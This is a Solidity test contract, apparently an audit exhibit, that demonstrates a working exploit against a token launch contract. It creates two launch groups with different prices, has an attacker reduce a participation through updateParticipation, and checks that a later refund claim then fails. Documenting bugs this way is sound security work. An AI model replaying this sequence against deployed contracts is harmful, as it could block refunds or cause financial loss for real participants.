// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_312_L11b1_r2 is ExhibitHarness {
    bytes32 constant GROUP_B = keccak256("GROUP_B");
    bytes32 constant PART_A = keccak256("PART_A");
    bytes32 constant PART_B1 = keccak256("PART_B1");
    bytes32 constant PART_B2 = keccak256("PART_B2");
    bytes32 constant USER_A = bytes32(uint256(2));
    bytes32 constant USER_B = bytes32(uint256(1));

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupLaunchGroup(); // group A, price 1:1
        _createGroupB();     // group B, price 2:1
        _participateGroupA();
        _participateGroupB();

        _completeGroup(testLaunchGroupId);

        bytes memory dataA = _claimRefundData(testLaunchGroupId, PART_A, USER_A, user2);
        vm.prank(user2);
        bool okBefore = _probe("claimRefund", address(launch), dataA);
        assertTrue(okBefore, "probe before failed");

        _attacker(user1);
        _updateGroupB();
        _completeGroup(GROUP_B);

        bytes memory dataB = _claimRefundData(GROUP_B, PART_B2, USER_B, user1);
        vm.prank(user1);
        bool okAfter = _probe("claimRefund", address(launch), dataB);
        assertFalse(okAfter, "probe after succeeded");
    }

    function _createGroupB() private {
        CurrencyConfig memory cfg = CurrencyConfig({
            tokenPriceBps: 2 * 10 ** currency.decimals(),
            isEnabled: true
        });
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_B, address(currency), cfg, settings);
    }

    function _participateGroupA() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: PART_A,
            userId: USER_A,
            userAddress: user2,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user2);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _participateGroupB() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_B,
            launchParticipationId: PART_B1,
            userId: USER_B,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 2000 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateGroupB() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_B,
            prevLaunchParticipationId: PART_B1,
            newLaunchParticipationId: PART_B2,
            userId: USER_B,
            userAddress: user1,
            tokenAmount: 750 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user1);
        launch.updateParticipation(req, sig);
    }

    function _completeGroup(bytes32 groupId) private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(groupId, LaunchGroupStatus.COMPLETED);
    }

    function _claimRefundData(
        bytes32 groupId,
        bytes32 participationId,
        bytes32 userId,
        address user
    ) private view returns (bytes memory) {
        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        return abi.encodeWithSelector(Launch.claimRefund.selector, req, sig);
    }
}
